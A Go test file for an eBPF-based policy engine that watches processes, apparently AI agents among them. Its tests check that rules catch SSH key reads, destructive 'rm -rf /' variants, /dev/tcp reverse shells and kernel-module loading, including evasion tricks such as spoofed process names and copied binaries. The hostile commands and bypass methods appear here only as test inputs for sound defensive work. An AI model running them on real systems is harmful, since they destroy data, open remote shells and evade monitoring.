// SPDX-License-Identifier: Apache-2.0
package policy

import (
	"bytes"
	"encoding/binary"
	"strings"
	"testing"
	"time"

	"github.com/samyxo-bv/ringwall/internal/lineage"
	"github.com/samyxo-bv/ringwall/internal/model"
	"github.com/samyxo-bv/ringwall/internal/sensor"
)

func TestPolicyExePathExclusionCannotBeSpoofedByCommOrTmpCopy(t *testing.T) {
	eng, err := NewEngine([]Rule{
		{
			ID:       "RW-AGENT-001",
			Name:     "SSH private key access",
			Severity: model.SeverityCritical,
			Action:   model.ActionFreeze,
			Match: MatchSpec{
				EventTypes:      []model.EventType{model.EventOpen},
				PathGlobs:       []string{"**/.ssh/id_*"},
				ExcludeExePaths: []string{"/usr/bin/ssh", "/usr/bin/git"},
			},
		},
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	// Legitimate /usr/bin/ssh is excluded.
	legit := model.Event{Type: model.EventOpen, PID: 10, Comm: "ssh", Exe: "/usr/bin/ssh", Path: "/home/alice/.ssh/id_ed25519"}
	if matches, _, _ := eng.Evaluate(legit); len(matches) != 0 {
		t.Fatalf("expected /usr/bin/ssh to be excluded")
	}

	// Bypass attempt 1: cp /bin/cat /tmp/ssh; /tmp/ssh ~/.ssh/id_ed25519 -> MUST MATCH!
	spoofCopy := model.Event{Type: model.EventOpen, PID: 11, Comm: "ssh", Exe: "/tmp/ssh", Path: "/home/alice/.ssh/id_ed25519"}
	if matches, act, _ := eng.Evaluate(spoofCopy); len(matches) != 1 || act != model.ActionFreeze {
		t.Fatalf("expected /tmp/ssh copy bypass to be caught, got matches=%d action=%s", len(matches), act)
	}

	// Bypass attempt 2: prctl(PR_SET_NAME, "git") from /usr/bin/python3 -> MUST MATCH!
	spoofComm := model.Event{Type: model.EventOpen, PID: 12, Comm: "git", Exe: "/usr/bin/python3", Path: "/home/alice/.ssh/id_ed25519"}
	if matches, act, _ := eng.Evaluate(spoofComm); len(matches) != 1 || act != model.ActionFreeze {
		t.Fatalf("expected prctl(PR_SET_NAME,'git') bypass to be caught, got matches=%d action=%s", len(matches), act)
	}

	// Bypass attempt 3: unnormalized path /home/alice//.ssh/./id_rsa -> MUST MATCH!
	weirdPath := model.Event{Type: model.EventOpen, PID: 13, Comm: "cat", Exe: "/usr/bin/cat", Path: "/home/alice//.ssh/./id_rsa"}
	if matches, act, _ := eng.Evaluate(weirdPath); len(matches) != 1 || act != model.ActionFreeze {
		t.Fatalf("expected unnormalized path bypass to be caught, got matches=%d action=%s", len(matches), act)
	}

	// Scoped runtime allow requires exact full exe + path.
	eng.AddRuntimeAllow("RW-AGENT-001", "/usr/bin/cat", "/home/alice/.ssh/id_rsa")
	if matches, _, _ := eng.Evaluate(weirdPath); len(matches) != 0 {
		t.Fatalf("expected scoped allow on exact exe+path to match")
	}
	otherExe := weirdPath
	otherExe.Exe = "/usr/bin/python3"
	if matches, _, _ := eng.Evaluate(otherExe); len(matches) != 1 {
		t.Fatalf("runtime allow must stay bound to exact full exe path")
	}
}

func TestDestructiveRMAllBypassVariants(t *testing.T) {
	eng, err := NewEngine([]Rule{
		{
			ID:       "RW-AGENT-003",
			Name:     "Destructive rm",
			Severity: model.SeverityCritical,
			Action:   model.ActionKill,
			Match: MatchSpec{
				EventTypes:    []model.EventType{model.EventExec},
				DestructiveRM: true,
			},
		},
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	shouldCatch := [][]string{
		{"rm", "-rf", "--no-preserve-root", "/"},
		{"rm", "-r", "-f", "/"},
		{"rm", "-r", "/usr"},
		{"rm", "--r", "/usr"},
		{"rm", "--rec", "--forc", "/usr"},
		{"rm", "-rf", "--", "/"},
		{"rm", "-Rf", "/"},
		{"/bin/rm", "-rf", "/"},
		{"/usr/bin/rm", "--recursive", "--force", "/etc"},
		{"rm", "-rf", "/home/operator"},
		{"rm", "-rf", "/var/lib"},
		{"rm", "-rf", "/usr/local"},
		{"rm", "-fr", "~"},
		{"bash", "-c", "rm -r -f -- /home"},
		{"bash", "-c", "cd / && rm -r usr"},
	}
	for _, argv := range shouldCatch {
		ev := model.Event{Type: model.EventExec, Exe: argv[0], Argv: argv}
		matches, act, _ := eng.Evaluate(ev)
		if len(matches) != 1 || act != model.ActionKill {
			t.Errorf("expected destructive rm %v to be caught with kill, got matches=%d act=%s", argv, len(matches), act)
		}
	}

	// Relative targets resolved against ev.Cwd (e.g. cd / && rm -r usr; cd /home && rm -r operator).
	relDangerous := []model.Event{
		{Type: model.EventExec, Exe: "/usr/bin/rm", Cwd: "/", Argv: []string{"rm", "-r", "usr"}},
		{Type: model.EventExec, Exe: "/usr/bin/rm", Cwd: "/etc", Argv: []string{"rm", "--r", "."}},
		{Type: model.EventExec, Exe: "/usr/bin/rm", Cwd: "/home", Argv: []string{"rm", "-r", "operator"}},
		{Type: model.EventExec, Exe: "/usr/bin/rm", Cwd: "/home/alice/project", Argv: []string{"rm", "-rf", "../.."}},
		{Type: model.EventExec, Exe: "/usr/bin/bash", Cwd: "/", Argv: []string{"bash", "-c", "rm -r usr 2>/dev/null || sleep 25"}},
	}
	for _, ev := range relDangerous {
		if matches, act, _ := eng.Evaluate(ev); len(matches) != 1 || act != model.ActionKill {
			t.Errorf("expected relative destructive rm %+v to be caught with kill, got matches=%d act=%s", ev, len(matches), act)
		}
	}

	// Relative safe cleanup under a deep project subdir MUST NOT false-positive.
	relSafe := model.Event{Type: model.EventExec, Exe: "/usr/bin/rm", Cwd: "/home/alice/project", Argv: []string{"rm", "-rf", "dist"}}
	if matches, _, _ := eng.Evaluate(relSafe); len(matches) != 0 {
		t.Errorf("safe relative rm in project dir false-positived")
	}

	// >8 arguments (truncated eBPF argv, full cmdline preserved separately in ProcCmdline) MUST still match!
	longEv := model.Event{
		Type:        model.EventExec,
		Exe:         "/usr/bin/rm",
		Argv:        []string{"rm", "-rf", "a", "b", "c", "d", "e", "f"},
		Cmdline:     "rm -rf a b c d e f",
		ProcCmdline: "rm -rf a b c d e f g /usr",
	}
	if matches, act, _ := eng.Evaluate(longEv); len(matches) != 1 || act != model.ActionKill {
		t.Errorf("expected >8-arg rm to be caught via ProcCmdline, got matches=%d act=%s", len(matches), act)
	}

	// Real eBPF + /proc/cmdline shape for `bash -c 'rm -r /usr 2>/dev/null || sleep 25'`.
	bashRmEv := model.Event{
		Type:    model.EventExec,
		Exe:     "/usr/bin/bash",
		Argv:    []string{"bash", "-c", "rm -r /usr 2>/dev/null || sleep 25"},
		Cmdline: "bash -c rm -r /usr 2>/dev/null || sleep 25",
	}
	if matches, act, _ := eng.Evaluate(bashRmEv); len(matches) != 1 || act != model.ActionKill {
		t.Errorf("expected bash -c rm -r /usr to be caught with kill, got matches=%d act=%s", len(matches), act)
	}

	// Normal safe cleanup MUST NOT false-positive.
	safe := [][]string{
		{"rm", "-rf", "/tmp/my-build-dir"},
		{"rm", "-rf", "/var/tmp/cache"},
		{"rm", "-rf", "/home/alice/project/dist"},
		{"rm", "-f", "/home/alice/project/dist/app.o"},
		{"ls", "-rf", "/"},
	}
	for _, argv := range safe {
		ev := model.Event{Type: model.EventExec, Exe: "/usr/bin/" + argv[0], Argv: argv}
		if matches, _, _ := eng.Evaluate(ev); len(matches) != 0 {
			t.Errorf("safe command %v false-positived as destructive rm", argv)
		}
	}
}

func TestMatchGlobDoubleStar(t *testing.T) {
	cases := []struct {
		pat, val string
		want     bool
	}{
		{"**/.ssh/id_*", "/home/user/.ssh/id_rsa", true},
		{"**/.ssh/id_*", "/root/.ssh/id_ed25519", true},
		{"**/.ssh/id_*", "/.ssh/id_ed25519", true},
		{"**/.ssh/id_*", "/mnt/.ssh/id_ed25519", true},
		{"**/.ssh/id_*", "/home/user/.ssh/config", false},
		{"/etc/shadow", "/etc/shadow", true},
		{"/etc/cron.d/*", "/etc/cron.d/evil", true},
		{"**/.aws/credentials", "/home/dev/.aws/credentials", true},
	}
	for _, tc := range cases {
		if got := matchGlob(tc.pat, tc.val); got != tc.want {
			t.Errorf("matchGlob(%q, %q) = %v, want %v", tc.pat, tc.val, got, tc.want)
		}
	}
}

func TestCmdlineRegexMatchesBothKernelCmdlineAndProcCmdline(t *testing.T) {
	eng, err := NewEngine([]Rule{
		{
			ID:       "RW-CORE-001",
			Name:     "Reverse shell",
			Severity: model.SeverityCritical,
			Action:   model.ActionKill,
			Match: MatchSpec{
				EventTypes:   []model.EventType{model.EventExec},
				CmdlineRegex: []string{`/dev/(tcp|udp)/[0-9a-zA-Z\.\-]+/[0-9]+`},
			},
		},
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	// Process rewrote argv0 in /proc/cmdline; kernel eBPF Cmdline MUST still match.
	ev1 := model.Event{
		Type:        model.EventExec,
		Cmdline:     "bash -c /dev/tcp/198.51.100.42/4444",
		ProcCmdline: "harmless-padding-longer-than-original-cmdline-value",
	}
	if matches, act, _ := eng.Evaluate(ev1); len(matches) != 1 || act != model.ActionKill {
		t.Fatalf("expected kernel Cmdline match even when ProcCmdline rewritten, got matches=%d act=%s", len(matches), act)
	}

	// Truncated eBPF argv (>8 args); fuller ProcCmdline MUST also match.
	ev2 := model.Event{
		Type:        model.EventExec,
		Cmdline:     "bash -c echo 1 2 3 4 5",
		ProcCmdline: "bash -c echo 1 2 3 4 5 && exec /dev/tcp/198.51.100.42/4444",
	}
	if matches, act, _ := eng.Evaluate(ev2); len(matches) != 1 || act != model.ActionKill {
		t.Fatalf("expected ProcCmdline match for >8-arg execve, got matches=%d act=%s", len(matches), act)
	}
}

func hasRule(matches []model.PolicyMatch, id string) bool {
	for _, m := range matches {
		if m.RuleID == id {
			return true
		}
	}
	return false
}

func kmodExec(pid int, comm, exe, path, raw string, argv []string, parentExe string) model.Event {
	ev := model.Event{Type: model.EventExec, PID: pid, PPID: 1, Comm: comm, Exe: exe, Path: path, RawPath: raw, Argv: argv}
	if len(argv) > 0 {
		ev.Cmdline = strings.Join(argv, " ") // mirrors sensor.DecodeRawEvent
	}
	if parentExe != "" {
		ev.Ancestry = []model.ProcessInfo{{PID: 1, Comm: "x", Exe: parentExe}}
	}
	return ev
}

func TestCore006ModuleUtilityVariants(t *testing.T) {
	eng, err := LoadDirs([]string{"../../policies"})
	if err != nil {
		t.Fatalf("LoadDirs: %v", err)
	}
	const kmod = "/usr/bin/kmod"
	cases := []struct {
		name string
		ev   model.Event
		want bool
	}{
		{"modprobe symlink resolved to kmod (RawPath)", kmodExec(100, "bash", kmod, kmod, "/usr/sbin/modprobe", []string{"x", "evil"}, "/usr/bin/bash"), true},
		{"insmod via Path only", kmodExec(101, "bash", kmod, "/usr/sbin/insmod", "", []string{"insmod", "/tmp/evil.ko"}, "/usr/bin/bash"), true},
		{"rmmod via argv0", kmodExec(102, "bash", kmod, kmod, kmod, []string{"rmmod", "nf_tables"}, "/usr/bin/bash"), true},
		{"standalone insmod with spoofed argv0", kmodExec(103, "bash", "/usr/sbin/insmod", "/usr/sbin/insmod", "/usr/sbin/insmod", []string{"anything", "/tmp/evil.ko"}, "/usr/bin/bash"), true},
		{"argv0 with space before slash", kmodExec(104, "bash", kmod, kmod, kmod, []string{" /modprobe", "evil"}, "/usr/bin/bash"), true},
		{"argv0 dir with space", kmodExec(105, "bash", kmod, kmod, "/tmp/a b/insmod", []string{"/tmp/a b/insmod", "/tmp/evil.ko"}, "/usr/bin/bash"), true},
		{"double slash path", kmodExec(106, "bash", kmod, kmod, "//sbin/modprobe", []string{"x"}, "/usr/bin/bash"), true},
		{"kmod insert", kmodExec(107, "bash", kmod, kmod, kmod, []string{"/usr/bin/kmod", "insert", "/tmp/evil.ko"}, "/usr/bin/bash"), true},
		{"kmod -v insert", kmodExec(108, "bash", kmod, kmod, kmod, []string{"kmod", "-v", "insert", "x"}, "/usr/bin/bash"), true},
		{"kmod -- insert", kmodExec(109, "bash", kmod, kmod, kmod, []string{"kmod", "--", "insert", "x"}, "/usr/bin/bash"), true},
		{"kmod load", kmodExec(110, "bash", kmod, kmod, kmod, []string{"kmod", "load", "x"}, "/usr/bin/bash"), true},
		{"kmod remove spoofed argv0 with space", kmodExec(111, "bash", kmod, kmod, kmod, []string{" /kmod", "remove", "nf_tables"}, "/usr/bin/bash"), true},
		{"kmod subcommand only in ProcCmdline", func() model.Event {
			e := kmodExec(112, "bash", kmod, kmod, kmod, nil, "/usr/bin/bash")
			e.ProcCmdline = "kmod insert evil"
			return e
		}(), true},
		{"spoofed udevd comm in parent is still frozen", func() model.Event {
			e := kmodExec(113, "bash", kmod, kmod, "/usr/sbin/modprobe", []string{"modprobe", "x"}, "/usr/bin/bash")
			e.Ancestry[0].Comm = "systemd-udevd"
			return e
		}(), true},
		{"udevd parent allowed (usr/lib)", kmodExec(120, "modprobe", kmod, kmod, "/usr/sbin/modprobe", []string{"modprobe", "snd"}, "/usr/lib/systemd/systemd-udevd"), false},
		{"udevd parent allowed (lib)", kmodExec(121, "modprobe", kmod, kmod, "/usr/sbin/modprobe", []string{"modprobe", "snd"}, "/lib/systemd/systemd-udevd"), false},
		{"udevd parent allowed for kmod load", kmodExec(122, "kmod", kmod, kmod, kmod, []string{"kmod", "load", "snd"}, "/usr/lib/systemd/systemd-udevd"), false},
		{"empty path and argv", model.Event{Type: model.EventExec, PID: 130, Comm: "bash", Exe: "/usr/bin/ls"}, false},
		{"root path only", kmodExec(131, "bash", "/usr/bin/ls", "/", "/", []string{"/"}, "/usr/bin/bash"), false},
		{"backslash filename is not insmod", kmodExec(132, "bash", "/usr/bin/ls", "/tmp/foo\\insmod", "/tmp/foo\\insmod", []string{"foo\\insmod"}, "/usr/bin/bash"), false},
		{"kmod static-nodes benign", kmodExec(133, "bash", kmod, kmod, kmod, []string{"kmod", "static-nodes"}, "/usr/bin/bash"), false},
		{"kmod list benign", kmodExec(134, "bash", kmod, kmod, kmod, []string{"kmod", "list"}, "/usr/bin/bash"), false},
		{"truncated argv0 (127 slashes) on kmod", kmodExec(140, "bash", kmod, kmod, kmod, []string{strings.Repeat("/", 127), "nf_tables"}, "/usr/bin/bash"), true},
		{"truncated argv0 (a/ repeat) on kmod", kmodExec(141, "bash", kmod, kmod, kmod, []string{strings.Repeat("/a", 63) + "/", "nf_tables"}, "/usr/bin/bash"), true},
		{"ProcCmdline argv0 modprobe with long prefix", func() model.Event {
			e := kmodExec(142, "bash", kmod, kmod, kmod, []string{strings.Repeat("/", 100), "evil"}, "/usr/bin/bash")
			e.ProcCmdline = strings.Repeat("/", 128) + "modprobe evil"
			return e
		}(), true},
		{"truncated argv0 on kmod from udevd allowed", kmodExec(143, "kmod", kmod, kmod, kmod, []string{strings.Repeat("/", 127), "x"}, "/usr/lib/systemd/systemd-udevd"), false},
		{"depmod benign", kmodExec(144, "bash", kmod, kmod, "/usr/sbin/depmod", []string{"depmod", "-a"}, "/usr/bin/bash"), false},
		{"lsmod benign", kmodExec(135, "bash", kmod, kmod, "/usr/sbin/lsmod", []string{"lsmod"}, "/usr/bin/bash"), false},
		{"modinfo benign", kmodExec(136, "bash", kmod, kmod, "/usr/sbin/modinfo", []string{"modinfo", "x"}, "/usr/bin/bash"), false},
	}
	for _, tc := range cases {
		matches, act, _ := eng.Evaluate(tc.ev)
		got := hasRule(matches, "RW-CORE-006") || hasRule(matches, "RW-CORE-006B") || hasRule(matches, "RW-CORE-006C")
		if got != tc.want {
			t.Errorf("%s: matched=%v want=%v (matches=%v)", tc.name, got, tc.want, matches)
		}
		if tc.want && act != model.ActionFreeze {
			t.Errorf("%s: action=%s want freeze", tc.name, act)
		}
	}
}

type kmodProcReader struct {
	procs    map[int]model.ProcessInfo
	symlinks map[string]string
}

func (r kmodProcReader) ReadProcess(pid int) (model.ProcessInfo, bool) {
	p, ok := r.procs[pid]
	return p, ok
}
func (kmodProcReader) ReadFDPath(int, int32) (string, bool) { return "", false }
func (r kmodProcReader) ReadLink(_ int, p string) (string, bool) {
	s, ok := r.symlinks[p]
	return s, ok
}

// Full production path: DecodeRawEvent -> lineage.Enrich (rewrites Path to the symlink target,
// keeps RawPath) -> policy.Evaluate.
func TestCore006EndToEndDecodeEnrichEvaluate(t *testing.T) {
	eng, err := LoadDirs([]string{"../../policies"})
	if err != nil {
		t.Fatalf("LoadDirs: %v", err)
	}
	rd := kmodProcReader{
		procs: map[int]model.ProcessInfo{
			500: {PID: 500, PPID: 400, Comm: "bash", Exe: "/usr/bin/bash"},
			501: {PID: 501, PPID: 401, Comm: "modprobe", Exe: "/usr/bin/kmod"},
			400: {PID: 400, PPID: 1, Comm: "bash", Exe: "/usr/bin/bash"},
			401: {PID: 401, PPID: 1, Comm: "systemd-udevd", Exe: "/usr/lib/systemd/systemd-udevd"},
			502: {PID: 502, PPID: 402, Comm: "systemd-udevd", Exe: "/usr/bin/kmod"},
			402: {PID: 402, PPID: 1, Comm: "systemd-udevd", Exe: "/usr/bin/bash"},
		},
		symlinks: map[string]string{"/usr/sbin/modprobe": "/usr/bin/kmod"},
	}
	tr := lineage.NewTracker(rd)

	mk := func(pid, ppid uint32, argv ...string) model.Event {
		var raw sensor.RawEvent
		raw.Type = 1 // exec
		raw.PID = pid
		_ = ppid // PPID stays 0 like emit_exec; Enrich fills it from the live process
		raw.DirFD = -100
		copy(raw.Comm[:], "bash")
		copy(raw.Path[:], "/usr/sbin/modprobe")
		for i, a := range argv {
			copy(raw.Argv[i][:], a)
		}
		var buf bytes.Buffer
		if err := binary.Write(&buf, binary.LittleEndian, raw); err != nil {
			t.Fatal(err)
		}
		ev, err := sensor.DecodeRawEvent(buf.Bytes(), time.Now())
		if err != nil {
			t.Fatal(err)
		}
		tr.Enrich(&ev)
		return ev
	}

	ev := mk(500, 400, "spoofed", "evil")
	if ev.Path != "/usr/bin/kmod" || ev.RawPath != "/usr/sbin/modprobe" {
		t.Fatalf("enrich precondition: path=%q raw=%q", ev.Path, ev.RawPath)
	}
	if matches, act, _ := eng.Evaluate(ev); !hasRule(matches, "RW-CORE-006") || act != model.ActionFreeze {
		t.Fatalf("spoofed argv0 modprobe must freeze, matches=%v act=%s", matches, act)
	}

	ev = mk(501, 401, "modprobe", "snd")
	if len(ev.Ancestry) == 0 || ev.Ancestry[0].Exe != "/usr/lib/systemd/systemd-udevd" {
		t.Fatalf("ancestry precondition: %+v", ev.Ancestry)
	}
	if matches, _, _ := eng.Evaluate(ev); len(matches) != 0 {
		t.Fatalf("modprobe spawned by systemd-udevd must be allowed, matches=%v", matches)
	}

	ev = mk(502, 402, "modprobe", "snd") // parent comm spoofs udevd but exe is bash
	if matches, _, _ := eng.Evaluate(ev); !hasRule(matches, "RW-CORE-006") {
		t.Fatalf("spoofed udevd parent comm must not exclude, matches=%v", matches)
	}
}
